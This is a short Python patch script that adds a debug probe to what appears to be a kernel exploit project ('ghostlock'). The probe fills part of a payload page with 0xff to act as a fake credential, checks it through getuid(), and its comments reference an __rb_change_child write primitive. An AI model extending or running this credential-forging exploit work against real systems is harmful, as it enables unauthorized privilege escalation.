p = r"ghostlock-app\src\core\support\util.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

anchor = "            const bool force_cred_copy ="
assert anchor in s

add = nl.join([
    "            /* GLK_CRED_FF fills a page area with 0xff so it can serve as a",
    "             * deliberately-different cred: getuid() must then report 0xffffffff.",
    "             * The value written by the arm must be a *writable* address because",
    "             * __rb_change_child also stores into pc+8, which is why this probe",
    "             * lives inside the payload page. */",
    "            if (std::getenv(\"GLK_CRED_FF\") != nullptr) {",
    "                const size_t fo = 0x900;",
    "                for (size_t i = 0; i < 0x100; i++) p[fo + i] = 0xff;",
    "                pr_info(\"cred ff written at %#zx\\n\", fo);",
    "            }",
    anchor,
])
s = s.replace(anchor, add, 1)
open(p, 'w', encoding='utf-8', newline='').write(s)
print("GLK_CRED_FF added")
